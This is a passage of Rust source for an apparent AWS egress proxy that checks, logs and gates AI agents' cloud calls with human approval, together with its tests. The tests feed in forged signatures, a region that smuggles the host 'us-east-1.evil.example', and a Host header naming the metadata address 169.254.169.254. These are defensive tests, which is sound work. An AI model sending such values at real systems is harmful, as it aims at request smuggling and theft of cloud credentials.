    for (key, value) in &object {
        let key = key.to_ascii_lowercase();
        if let Some((_, _, prefix, kind)) = JSON_RESOURCE_KEYS
            .iter()
            .find(|(s, k, _, _)| *s == service && *k == key)
        {
            for name in json_names(value) {
                // `log-group:name:*` is the same group
                let name = name.map(|n| n.strip_suffix(":*").unwrap_or(n));
                resources.push(scope.arn(service, prefix, name, *kind));
            }
        } else if let Some((_, _, item_key, prefix, kind)) = NESTED_RESOURCE_KEYS
            .iter()
            .find(|(s, k, _, _, _)| *s == service && *k == key)
        {
            let Value::Array(items) = value else {
                resources.push(unknown());
                continue;
            };
            for item in items {
                let Value::Object(fields) = item else {
                    resources.push(unknown());
                    continue;
                };
                for (name, field) in fields {
                    if name.eq_ignore_ascii_case(item_key) {
                        resources.push(scope.arn(service, prefix, field.as_str(), *kind));
                    } else if resource_like(name) || names_a_resource(field) {
                        resources.push(unknown());
                    }
                }
            }
        } else if resource_like(&key) || names_a_resource(value) {
            resources.push(unknown());
        }
    }
    resources
}

/// A JSON body as one object, each key (in any case) once. Empty: no keys.
fn json_object(body: &[u8]) -> Option<serde_json::Map<String, Value>> {
    if body.iter().all(u8::is_ascii_whitespace) {
        return Some(serde_json::Map::new());
    }
    serde_json::from_slice::<UniqueKeys>(body)
        .ok()
        .map(|object| object.0)
}

/// A JSON object whose keys are each named once (any case): AWS and Nandi
/// then read the same value
struct UniqueKeys(serde_json::Map<String, Value>);

impl<'de> serde::Deserialize<'de> for UniqueKeys {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct Keys;
        impl<'de> serde::de::Visitor<'de> for Keys {
            type Value = UniqueKeys;
            fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
                f.write_str("a JSON object")
            }
            fn visit_map<A: serde::de::MapAccess<'de>>(
                self,
                mut map: A,
            ) -> Result<UniqueKeys, A::Error> {
                let mut seen = std::collections::HashSet::new();
                let mut object = serde_json::Map::new();
                while let Some((key, value)) = map.next_entry::<String, Value>()? {
                    if !seen.insert(key.to_ascii_lowercase()) {
                        return Err(serde::de::Error::custom("a key is named twice"));
                    }
                    object.insert(key, value);
                }
                Ok(UniqueKeys(object))
            }
        }
        deserializer.deserialize_map(Keys)
    }
}

/// The action of a JSON or Query call. Every place a request can name one
/// (`X-Amz-Target`, a CBOR `/service/.../operation/...` path, `Action=` in
/// the query or, for Query services, the body) must agree, so AWS runs
/// what was checked. [`check_headers`] already made the headers single and
/// signed.
fn rpc_action(
    protocol: Protocol,
    rest: &str,
    query: Option<&str>,
    headers: &HeaderMap,
    body: &[u8],
) -> Result<String, String> {
    let mut named: Vec<String> = Vec::new();
    if let Some(target) = headers.get("x-amz-target") {
        let target = target.to_str().map_err(|_| "X-Amz-Target isn't text")?;
        named.push(target.rsplit('.').next().unwrap_or_default().to_string());
    }
    let operation = rest
        .strip_prefix("/service/")
        .and_then(|path| path.split_once("/operation/"))
        .map(|(_, operation)| operation);
    match operation {
        Some(operation) => named.push(operation.to_string()),
        None if rest != "/" => return Err("This AWS call's path isn't supported".to_string()),
        None => {}
    }
    named.extend(form_values(query.unwrap_or_default(), "Action"));
    // Query services may read a body as a form whatever it claims to be
    if matches!(protocol, Protocol::Query | Protocol::Ec2) && !body.is_empty() {
        if !headers.contains_key(header::CONTENT_TYPE) {
            return Err("A request with a body needs a signed Content-Type".to_string());
        }
        let body = std::str::from_utf8(body).map_err(|_| "The form body isn't text")?;
        named.extend(form_values(body, "Action"));
    }
    let Some(first) = named.first() else {
        return Err("The request names no AWS action".to_string());
    };
    if named.iter().any(|action| action != first) {
        return Err("The request names more than one AWS action".to_string());
    }
    if first.is_empty() || first.len() > 128 || !first.chars().all(|c| c.is_ascii_alphanumeric()) {
        return Err("The AWS action name isn't valid".to_string());
    }
    Ok(first.clone())
}

/// Every value of `key` (any case) in a form or query string
fn form_values(form: &str, key: &str) -> Vec<String> {
    form_pairs(form)
        .into_iter()
        .filter(|(name, _)| name.eq_ignore_ascii_case(key))
        .map(|(_, value)| value)
        .collect()
}

fn form_pairs(form: &str) -> Vec<(String, String)> {
    let Ok(mut url) = reqwest::Url::parse("http://form.invalid/") else {
        return Vec::new();
    };
    url.set_query(Some(form));
    url.query_pairs()
        .map(|(name, value)| (name.into_owned(), value.into_owned()))
        .collect()
}

/// REST-JSON calls: actions from [`REST_JSON_ROUTES`] with the resources
/// their JSON body names, and Batch's tags on the ARN in the path
fn rest_json_call(
    service: &str,
    request: &ApiRequest<'_>,
    scope: &ArnScope<'_>,
) -> Result<ApiCall, String> {
    let unsupported = || format!("This AWS {service} call isn't supported through Nandi yet");
    let no_query = request.query.is_none_or(str::is_empty);
    if let Some(arn) = request.rest.strip_prefix("/v1/tags/") {
        if service != "batch" {
            return Err(unsupported());
        }
        let params = form_pairs(request.query.unwrap_or_default());
        let action = match *request.method {
            Method::GET if no_query => "ListTagsForResource",
            Method::POST if no_query => "TagResource",
            Method::DELETE if params.iter().all(|(name, _)| name == "tagKeys") => "UntagResource",
            _ => return Err(unsupported()),
        };
        let arn = percent_decode(arn).ok_or("The resource ARN isn't valid")?;
        if !arn.starts_with("arn:") {
            return Err("The resource ARN isn't valid".to_string());
        }
        return Ok(ApiCall {
            action: action.to_string(),
            resources: vec![scope.arn(service, "", Some(arn.as_str()), NameKind::ArnOnly)],
        });
    }
    let action = REST_JSON_ROUTES
        .iter()
        .find(|(s, path, _)| *s == service && *path == request.rest)
        .filter(|_| *request.method == Method::POST && no_query)
        .map(|(_, _, action)| (*action).to_string())
        .ok_or_else(unsupported)?;
    Ok(ApiCall {
        action,
        resources: json_resources(service, request.body, scope),
    })
}

/// S3, path-style (`/bucket/key`): listing buckets and objects, a bucket's
/// region, and reading, writing and deleting single objects. Anything else
/// (ACLs, policies, multipart uploads, copies) is refused.
fn s3_call(
    method: &Method,
    rest: &str,
    query: Option<&str>,
    headers: &HeaderMap,
    scope: &ArnScope<'_>,
) -> Result<ApiCall, String> {
    const UNSUPPORTED: &str = "This S3 call isn't supported through Nandi yet (listing buckets and objects, and reading, writing or deleting single objects)";
    let path = rest.strip_prefix('/').unwrap_or(rest);
    let params = form_pairs(query.unwrap_or_default());
    let only = |allowed: &[&str]| {
        params
            .iter()
            .all(|(name, _)| name == "x-id" || allowed.contains(&name.as_str()))
    };
    // The SDK's `x-id` names the action; it must be the one checked
    let checked = |action: &'static str| -> Result<&'static str, String> {
        if params
            .iter()
            .any(|(name, value)| name == "x-id" && value != action)
        {
            return Err(UNSUPPORTED.to_string());
        }
        Ok(action)
    };
    if path.is_empty() {
        if *method != Method::GET || !only(&S3_LIST_BUCKETS_PARAMS) {
            return Err(UNSUPPORTED.to_string());
        }
        return Ok(ApiCall {
            action: checked("ListBuckets")?.to_string(),
            resources: Vec::new(),
        });
    }
    let (bucket, key) = match path.split_once('/') {
        Some((bucket, key)) => (bucket, Some(key).filter(|k| !k.is_empty())),
        None => (path, None),
    };
    if !valid_bucket(bucket) {
        return Err(UNSUPPORTED.to_string());
    }
    let names_location = params.iter().any(|(name, _)| name == "location");
    let action = match (method, key) {
        (&Method::GET, None) if names_location && only(&["location"]) => "GetBucketLocation",
        (&Method::HEAD, None) if only(&[]) => "HeadBucket",
        (&Method::GET, None) if only(&S3_LIST_PARAMS) => {
            if params.iter().any(|(k, v)| k == "list-type" && v == "2") {
                "ListObjectsV2"
            } else {
                "ListObjects"
            }
        }
        (&Method::GET, Some(_)) if only(&[]) => "GetObject",
        (&Method::HEAD, Some(_)) if only(&[]) => "HeadObject",
        (&Method::PUT, Some(_)) if only(&[]) && !headers.contains_key("x-amz-copy-source") => {
            "PutObject"
        }
        (&Method::DELETE, Some(_)) if only(&[]) => "DeleteObject",
        _ => return Err(UNSUPPORTED.to_string()),
    };
    let action = checked(action)?;
    let partition = &scope.partition;
    let resource = match key {
        Some(key) => {
            let key = percent_decode(key).ok_or("The object key isn't valid")?;
            format!("arn:{partition}:s3:::{bucket}/{key}")
        }
        None => format!("arn:{partition}:s3:::{bucket}"),
    };
    Ok(ApiCall {
        action: action.to_string(),
        resources: vec![resource],
    })
}

/// 3 to 63 of lowercase letters, digits, `.` and `-`
fn valid_bucket(bucket: &str) -> bool {
    (3..=63).contains(&bucket.len())
        && bucket
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '.' || c == '-')
}

/// An error the way `protocol`'s SDKs read one, so the agent sees our
/// message
fn aws_error(protocol: Protocol, status: StatusCode, code: &str, message: &str) -> Response {
    let escaped = xml_escape(message);
    match protocol {
        Protocol::Json | Protocol::RestJson => {
            let code = if code.ends_with("Exception") {
                code.to_string()
            } else {
                format!("{code}Exception")
            };
            let content_type = if protocol == Protocol::Json {
                "application/x-amz-json-1.1"
            } else {
                "application/json"
            };
            let body = json!({ "__type": code, "message": message }).to_string();
            (
                status,
                [
                    (header::CONTENT_TYPE, content_type.to_string()),
                    (HeaderName::from_static("x-amzn-errortype"), code),
                ],
                body,
            )
                .into_response()
        }
        Protocol::Query => xml_error(
            status,
            format!("<ErrorResponse><Error><Type>Sender</Type><Code>{code}</Code><Message>{escaped}</Message></Error><RequestId>nandi</RequestId></ErrorResponse>"),
        ),
        Protocol::Ec2 => xml_error(
            status,
            format!("<Response><Errors><Error><Code>{code}</Code><Message>{escaped}</Message></Error></Errors><RequestID>nandi</RequestID></Response>"),
        ),
        Protocol::RestXml => xml_error(
            status,
            format!("<Error><Code>{code}</Code><Message>{escaped}</Message></Error>"),
        ),
    }
}

fn xml_error(status: StatusCode, body: String) -> Response {
    (status, [(header::CONTENT_TYPE, "text/xml")], body).into_response()
}

fn xml_escape(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

#[cfg(test)]
mod tests {
    use super::super::tests::context;
    use super::*;
    use crate::runtime::ProxyTokens;
    use crate::services::egress::capabilities::Capabilities;
    use crate::services::egress::credentials::StsCredentials;
    use std::sync::Mutex;
    use tower::ServiceExt;

    const SESSION_KEY: &str = "ASIASESSIONEXAMPLE";
    const SESSION_SECRET: &str = "session-secret-example";
    const SESSION_TOKEN: &str = "session-token-example";
    const HOST: &str = "nandi-egress:11435";
    const FORM: &str = "application/x-www-form-urlencoded; charset=utf-8";

    fn capabilities() -> Capabilities {
        serde_yaml::from_str::<Capabilities>(
            r#"
aws:
  regions: [us-east-1]
  services:
    - service: ec2
      actions: ["Describe*", TerminateInstances]
    - service: logs
      actions: [DescribeLogGroups]
"#,
        )
        .unwrap()
        .validate()
        .unwrap()
    }

    /// One request the fake AWS got
    #[derive(Debug, Clone)]
    struct Seen {
        host: String,
        /// Its SigV4 checks out with the session's keys
        verified: bool,
        security_token: Option<String>,
        /// Every header, `name: value` per line
        headers: String,
    }

    type SeenLog = Arc<Mutex<Vec<Seen>>>;
    type Entries = Arc<Mutex<Vec<EgressLogEntry>>>;

    const OK_BODY: &str = "<DescribeInstancesResponse/>";
    const EXPIRED_BODY: &str = "<ErrorResponse><Error><Code>ExpiredToken</Code><Message>The security token included in the request is expired</Message></Error></ErrorResponse>";
    const DENIED_BODY: &str = "<Response><Errors><Error><Code>UnauthorizedOperation</Code><Message>You are not authorized to perform this operation. User: arn:aws:sts::123456789012:assumed-role/nandi-agents/writer is not authorized</Message></Error></Errors></Response>";

    /// A fake AWS endpoint that checks each request's signature against the
    /// session's keys, and answers `status` with `answer`
    async fn fake_aws(status: StatusCode, answer: &'static str) -> (u16, SeenLog) {
        let seen: SeenLog = Arc::default();
        let kept = seen.clone();
        let app = Router::new().fallback(move |request: Request| {
            let kept = kept.clone();
            async move {
                let (parts, body) = request.into_parts();
                let body = to_bytes(body, usize::MAX).await.unwrap();
                let header = |name: &str| {
                    parts
                        .headers
                        .get(name)
                        .and_then(|v| v.to_str().ok())
                        .map(str::to_string)
                };
                let verified = header("authorization")
                    .as_deref()
                    .and_then(parse_authorization)
                    .is_some_and(|auth| {
                        auth.key_id == SESSION_KEY
                            && verify_signature(
                                &parts.method,
                                &parts.uri,
                                &parts.headers,
                                &body,
                                &auth,
                                SESSION_SECRET,
                                SystemTime::now(),
                            )
                            .is_ok()
                    });
                let headers = parts
                    .headers
                    .iter()
                    .map(|(n, v)| format!("{n}: {}", v.to_str().unwrap_or_default()))
                    .collect::<Vec<_>>()
                    .join("\n");
                kept.lock().unwrap().push(Seen {
                    host: header("host").unwrap_or_default(),
                    verified,
                    security_token: header("x-amz-security-token"),
                    headers,
                });
                (status, answer).into_response()
            }
        });
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            axum::serve(listener, app).await.unwrap();
        });
        (port, seen)
    }

    /// The endpoint with every agent holding [`capabilities`], its session
    /// fixed, its AWS at `upstream`, its log kept in `entries`
    fn proxy(tokens: ProxyTokens, upstream: u16, entries: Entries) -> Router {
        proxy_with(tokens, upstream, entries, fixed_session())
    }

    /// Nobody to ask about changes: the agent has no current run
    fn no_run() -> (FindRunFn, AskFn) {
        let find_run: FindRunFn = Arc::new(|_| Box::pin(async { None }));
        let ask: AskFn = Arc::new(|_, _| Box::pin(async { Asked::NoRun }));
        (find_run, ask)
    }

    /// The agent's current run is whatever `current` names
    fn runs(current: Arc<Mutex<String>>) -> FindRunFn {
        Arc::new(move |_| {
            let id = current.lock().unwrap().clone();
            Box::pin(async move {
                Some(AskRun {
                    id,
                    unattended: false,
                    others: Vec::new(),
                })
            })
        })
    }

    /// [`proxy`] with its own session
    fn proxy_with(
        tokens: ProxyTokens,
        upstream: u16,
        entries: Entries,
        session: SessionFn,
    ) -> Router {
        let (find_run, ask) = no_run();
        build(
            tokens,
            upstream,
            entries,
            session,
            (capabilities(), ask, Duration::from_secs(5)),
            find_run,
        )
    }

    fn build(
        tokens: ProxyTokens,
        upstream: u16,
        entries: Entries,
        session: SessionFn,
        (capabilities, ask, hold): (Capabilities, AskFn, Duration),
        find_run: FindRunFn,
    ) -> Router {
        let endpoint: EndpointFn =
            Arc::new(move |_: &AwsService, _: &str| format!("http://127.0.0.1:{upstream}"));
        let log: LogFn = Arc::new(move |entry: EgressLogEntry| -> BoxFuture<'static, ()> {
            entries.lock().unwrap().push(entry);
            Box::pin(async {})
        });
        router_with(ProxyState {
            context: context(tokens, capabilities),
            session,
            endpoint,
            log,
            client: upstream_client(),
            find_run,
            ask,
            gate: Arc::default(),
            hold,
        })
    }

    /// The person: each card is kept, and answered with the next answer
    /// sent (or waits for one)
    struct Person {
        cards: Arc<Mutex<Vec<Value>>>,
        answer: tokio::sync::mpsc::UnboundedSender<Asked>,
    }

    fn person() -> (AskFn, Person) {
        let (answer, answers) = tokio::sync::mpsc::unbounded_channel();
        let answers = Arc::new(tokio::sync::Mutex::new(answers));
        let cards: Arc<Mutex<Vec<Value>>> = Arc::default();
        let kept = cards.clone();
        let ask: AskFn = Arc::new(move |_run, card| {
            kept.lock().unwrap().push(card);
            let answers = answers.clone();
            Box::pin(async move { answers.lock().await.recv().await.unwrap_or(Asked::Expired) })
        });
        (ask, Person { cards, answer })
    }

    /// The endpoint with the default session, `capabilities`, `ask` and
    /// `hold`, its agent in run `r1`
    fn gated(
        tokens: ProxyTokens,
        upstream: u16,
        entries: Entries,
        gate: (Capabilities, AskFn, Duration),
    ) -> Router {
        let current = Arc::new(Mutex::new("r1".to_string()));
        gated_in(tokens, upstream, entries, gate, runs(current))
    }

    /// [`gated`], its agent's run from `find_run`
    fn gated_in(
        tokens: ProxyTokens,
        upstream: u16,
        entries: Entries,
        gate: (Capabilities, AskFn, Duration),
        find_run: FindRunFn,
    ) -> Router {
        build(tokens, upstream, entries, fixed_session(), gate, find_run)
    }

    fn fixed_session() -> SessionFn {
        Arc::new(|_, _, _| {
            Box::pin(async {
                Ok(AgentSession {
                    credentials: StsCredentials {
                        access_key: SESSION_KEY.into(),
                        secret_key: SESSION_SECRET.into(),
                        session_token: SESSION_TOKEN.into(),
                        expires_at: SystemTime::now() + Duration::from_secs(3600),
                    },
                    region: "us-east-1".into(),
                })
            })
        })
    }

    /// A request signed the way an SDK signs it, as `key_id` with `secret`
    #[allow(clippy::too_many_arguments)]
    fn signed_as(
        key_id: &str,
        secret: &str,
        method: &str,
        path: &str,
        headers: &[(&str, &str)],
        body: &[u8],
        scope: (&str, &str),
        host: &str,
    ) -> axum::http::Request<Body> {
        let (service, region) = scope;
        let keys = SignInKeys {
            access_key: key_id.to_string(),
            secret_key: secret.to_string(),
            session_token: None,
            expires_at: None,
            region: region.to_string(),
        };
        let url = format!("http://{host}{path}");
        let signature = sign_with(
            &keys,
            service,
            region,
            method,
            &url,
            headers,
            body,
            SystemTime::now(),
            upstream_settings(service == "s3"),
        )
        .unwrap();
        let mut request = axum::http::Request::builder()
            .method(method)
            .uri(path)
            .header(header::HOST, host);
        for (name, value) in headers.iter().copied() {
            request = request.header(name, value);
        }
        for (name, value) in &signature {
            request = request.header(name.as_str(), value.as_str());
        }
        request.body(Body::from(body.to_vec())).unwrap()
    }

    /// An EC2 call the agent holding `token` signed
    fn ec2(token: &str, form: &str) -> axum::http::Request<Body> {
        signed_as(
            &placeholder_access_key_id(token),
            token,
            "POST",
            "/aws/sigv4/",
            &[("content-type", FORM)],
            form.as_bytes(),
            ("ec2", "us-east-1"),
            HOST,
        )
    }

    async fn send(app: &Router, request: axum::http::Request<Body>) -> (StatusCode, String) {
        let response = app.clone().oneshot(request).await.unwrap();
        let status = response.status();
        let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
        (status, String::from_utf8_lossy(&body).into_owned())
    }

    fn setup() -> (ProxyTokens, String, Entries) {
        let tokens = ProxyTokens::default();
        let token = tokens.issue("writer");
        (tokens, token, Arc::default())
    }

    #[tokio::test]
    async fn forged_signature_is_refused() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());
        let describe = "Action=DescribeInstances&Version=2016-11-15";

        // The right key ID, the wrong secret
        let forged = signed_as(
            &placeholder_access_key_id(&token),
            "not-the-token",
            "POST",
            "/aws/sigv4/",
            &[("content-type", FORM)],
            describe.as_bytes(),
            ("ec2", "us-east-1"),
            HOST,
        );
        let (status, body) = send(&app, forged).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("SignatureDoesNotMatch"), "{body}");

        // Signed for one body, sent with another
        let (parts, _) = ec2(&token, describe).into_parts();
        let tampered = axum::http::Request::from_parts(
            parts,
            Body::from("Action=DescribeInstances&Version=2016-11-15&DryRun=false"),
        );
        let (status, _) = send(&app, tampered).await;
        assert_eq!(status, StatusCode::FORBIDDEN);

        // A key ID no agent holds, and no signature at all
        let unknown = signed_as(
            &placeholder_access_key_id("someone-else"),
            "someone-else",
            "POST",
            "/aws/sigv4/",
            &[("content-type", FORM)],
            describe.as_bytes(),
            ("ec2", "us-east-1"),
            HOST,
        );
        let (status, body) = send(&app, unknown).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("InvalidClientTokenId"), "{body}");
        let unsigned = axum::http::Request::post("/aws/sigv4/")
            .header(header::CONTENT_TYPE, FORM)
            .body(Body::from(describe))
            .unwrap();
        let (status, _) = send(&app, unsigned).await;
        assert_eq!(status, StatusCode::FORBIDDEN);

        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        let entries = entries.lock().unwrap();
        assert_eq!(entries.len(), 4);
        assert!(entries.iter().all(|e| !e.allowed));
        assert_eq!(entries[0].agent_id, "writer");
    }

    #[tokio::test]
    async fn unknown_service_is_refused() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());
        for service in ["sqs", "sts", "iam", "kms"] {
            let request = signed_as(
                &placeholder_access_key_id(&token),
                &token,
                "POST",
                "/aws/sigv4/",
                &[("content-type", FORM)],
                b"Action=GetCallerIdentity&Version=2011-06-15",
                (service, "us-east-1"),
                HOST,
            );
            let (status, body) = send(&app, request).await;
            assert_eq!(status, StatusCode::FORBIDDEN, "{service}");
            assert!(body.contains("AccessDenied"), "{service}: {body}");
        }
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        assert!(entries.lock().unwrap().iter().all(|e| !e.allowed));
    }

    #[tokio::test]
    async fn forged_region_is_refused() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());
        // Not one of the agent's regions; not a region at all (it would
        // become part of the upstream host)
        for region in ["eu-west-1", "us-east-1.evil.example", "169"] {
            let request = signed_as(
                &placeholder_access_key_id(&token),
                &token,
                "POST",
                "/aws/sigv4/",
                &[("content-type", FORM)],
                b"Action=DescribeInstances&Version=2016-11-15",
                ("ec2", region),
                HOST,
            );
            let (status, _) = send(&app, request).await;
            assert_eq!(status, StatusCode::FORBIDDEN, "{region}");
        }
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        assert_eq!(entries.lock().unwrap().len(), 3);
    }

    #[tokio::test]
    async fn host_header_never_picks_upstream() {
        // In production the upstream comes from the table alone
        let ec2 = find_service("ec2").unwrap();
        assert_eq!(
            aws_endpoint(ec2, "us-east-1"),
            "https://ec2.us-east-1.amazonaws.com"
        );
        assert_eq!(
            aws_endpoint(find_service("monitoring").unwrap(), "cn-north-1"),
            "https://monitoring.cn-north-1.amazonaws.com.cn"
        );

        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries);
        // Signed for (and naming) the metadata address
        let request = signed_as(
            &placeholder_access_key_id(&token),
            &token,
            "POST",
            "/aws/sigv4/",
            &[("content-type", FORM)],
            b"Action=DescribeInstances&Version=2016-11-15",
            ("ec2", "us-east-1"),
            "169.254.169.254",
        );
        let (status, _) = send(&app, request).await;
        assert_eq!(status, StatusCode::OK);
        let seen = seen.lock().unwrap();
        assert_eq!(seen.len(), 1);
        assert_eq!(seen[0].host, format!("127.0.0.1:{port}"));
        assert!(!seen[0].headers.contains("169.254.169.254"));
    }

    #[tokio::test]
    async fn resigned_request_verifies_at_fake_upstream() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries);
        let (status, body) = send(
            &app,
            ec2(&token, "Action=DescribeInstances&Version=2016-11-15"),
        )
        .await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(body, "<DescribeInstancesResponse/>");

        let seen = seen.lock().unwrap();
        assert_eq!(seen.len(), 1);
        assert!(seen[0].verified, "signed with the session's keys");
        assert_eq!(seen[0].security_token.as_deref(), Some(SESSION_TOKEN));
        let placeholder = placeholder_access_key_id(&token);
        assert!(
            !seen[0].headers.contains(&placeholder),
            "placeholder key gone"
        );
        assert!(!seen[0].headers.contains(&token), "proxy token gone");
    }

    #[tokio::test]
    async fn every_call_logged_without_query_or_secrets() {
        let (port, _seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());
        let placeholder = placeholder_access_key_id(&token);
        // Allowed, with the action and a filter in the query
        let get = signed_as(
            &placeholder,
            &token,
            "GET",
            "/aws/sigv4/?Action=DescribeInstances&Version=2016-11-15&Filter.1.Name=tag%3Asecretname",
            &[],
            b"",
            ("ec2", "us-east-1"),
            HOST,
        );
        assert_eq!(send(&app, get).await.0, StatusCode::OK);
        // Allowed, in a form body
        let post = ec2(
            &token,
            "Action=DescribeVolumes&Version=2016-11-15&Filter.1.Value=bodysecret",
        );
        assert_eq!(send(&app, post).await.0, StatusCode::OK);
        // Refused: not granted
        let denied = ec2(
            &token,
            "Action=RunInstances&Version=2016-11-15&UserData=userdatasecret",
        );
        assert_eq!(send(&app, denied).await.0, StatusCode::FORBIDDEN);

        let entries = entries.lock().unwrap();
        assert_eq!(entries.len(), 3, "every call");
        assert_eq!(entries[0].target, "ec2:DescribeInstances us-east-1");
        assert!(entries[0].allowed && entries[1].allowed && !entries[2].allowed);
        assert!(entries.iter().all(|e| e.kind == EgressKind::Aws));
        let logged = serde_json::to_string(&*entries).unwrap();
        for secret in [
            "secretname",
            "bodysecret",
            "userdatasecret",
            "Version=",
            "?",
            token.as_str(),
            placeholder.as_str(),
            SESSION_KEY,
            SESSION_SECRET,
            SESSION_TOKEN,
        ] {
            assert!(!logged.contains(secret), "{secret} in {logged}");
        }
    }

    const TERMINATE: &str = "Action=TerminateInstances&Version=2016-11-15&InstanceId.1=i-1";

    /// An EC2 call as the SDK sends it again: a new signature, the same call
    fn ec2_attempt(token: &str, form: &str, attempt: u32) -> axum::http::Request<Body> {
        let attempt = format!("attempt={attempt}; max=10");
        signed_as(
            &placeholder_access_key_id(token),
            token,
            "POST",
            "/aws/sigv4/",
            &[
                ("content-type", FORM),
                ("amz-sdk-request", attempt.as_str()),
            ],
            form.as_bytes(),
            ("ec2", "us-east-1"),
            HOST,
        )
    }

    /// The request in the background, while the test plays the person
    fn in_background(
        app: &Router,
        request: axum::http::Request<Body>,
    ) -> tokio::task::JoinHandle<(StatusCode, String)> {
        let app = app.clone();
        tokio::spawn(async move { send(&app, request).await })
    }

    #[tokio::test]
    async fn wildcard_action_grant_allows_describe_denies_terminate() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let describing = serde_yaml::from_str::<Capabilities>(
            r#"
aws:
  regions: [us-east-1]
  services:
    - service: ec2
      actions: ["Describe*"]
"#,
        )
        .unwrap()
        .validate()
        .unwrap();
        let (ask, person) = person();
        // Were it asked, the person would approve
        person.answer.send(Asked::Approved).unwrap();
        let app = gated(
            tokens,
            port,
            entries.clone(),
            (describing, ask, Duration::from_secs(5)),
        );
        for action in ["DescribeInstances", "DescribeVolumes"] {
            let form = format!("Action={action}&Version=2016-11-15");
            assert_eq!(send(&app, ec2(&token, &form)).await.0, StatusCode::OK);
        }
        let (status, body) = send(&app, ec2_attempt(&token, TERMINATE, 1)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("not granted"), "{body}");

        assert!(person.cards.lock().unwrap().is_empty(), "never asked");
        assert_eq!(seen.lock().unwrap().len(), 2, "only the reads ran");
        let entries = entries.lock().unwrap();
        assert!(entries[0].allowed && entries[1].allowed && !entries[2].allowed);
    }

    #[tokio::test]
    async fn ungranted_action_403_and_logged() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let (ask, person) = person();
        person.answer.send(Asked::Approved).unwrap();
        let app = gated(
            tokens,
            port,
            entries.clone(),
            (capabilities(), ask, Duration::from_secs(5)),
        );
        let (status, body) =
            send(&app, ec2(&token, "Action=RunInstances&Version=2016-11-15")).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("<Code>AccessDenied</Code>"), "{body}");
        assert!(person.cards.lock().unwrap().is_empty(), "never asked");
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        let entries = entries.lock().unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].target, "ec2:RunInstances us-east-1");
        assert_eq!(entries[0].status, Some(403));
        assert!(!entries[0].allowed);
    }

    #[tokio::test]
    async fn change_waits_for_approval_and_decline_makes_no_upstream_call() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let (ask, person) = person();
        let app = gated(
            tokens,
            port,
            entries.clone(),
            (capabilities(), ask, Duration::from_secs(10)),
        );
        let pending = in_background(&app, ec2_attempt(&token, TERMINATE, 1));
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(!pending.is_finished(), "held for the person");
        {
            let cards = person.cards.lock().unwrap();
            assert_eq!(cards.len(), 1);
            assert_eq!(cards[0]["service"], "ec2");
            assert_eq!(cards[0]["action"], "TerminateInstances");
            assert_eq!(cards[0]["region"], "us-east-1");
            assert_eq!(cards[0]["agent"], "writer");
        }
        assert!(seen.lock().unwrap().is_empty(), "not sent while it waits");

        person.answer.send(Asked::Declined).unwrap();
        let (status, body) = pending.await.unwrap();
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("didn't approve"), "{body}");
        // Its retry is refused at once, with no new card; so is the same
        // kind of call in this run
        let (status, _) = send(&app, ec2_attempt(&token, TERMINATE, 2)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        let near = TERMINATE.replace("i-1", "i-2");
        let (status, body) = send(&app, ec2_attempt(&token, &near, 1)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("didn't approve"), "{body}");
        assert_eq!(person.cards.lock().unwrap().len(), 1);

        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        assert!(entries.lock().unwrap().iter().all(|e| !e.allowed));
    }

    #[tokio::test]
    async fn approve_then_exactly_one_upstream_call() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let (ask, person) = person();
        let app = gated(
            tokens,
            port,
            entries.clone(),
            (capabilities(), ask, Duration::from_secs(10)),
        );
        let pending = in_background(&app, ec2_attempt(&token, TERMINATE, 1));
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(!pending.is_finished(), "held for the person");
        assert!(seen.lock().unwrap().is_empty());

        person.answer.send(Asked::Approved).unwrap();
        let (status, body) = pending.await.unwrap();
        assert_eq!(status, StatusCode::OK);
        assert_eq!(body, OK_BODY);
        let seen = seen.lock().unwrap();
        assert_eq!(seen.len(), 1, "exactly one call");
        assert!(seen[0].verified, "signed with the session's keys");
        let entries = entries.lock().unwrap();
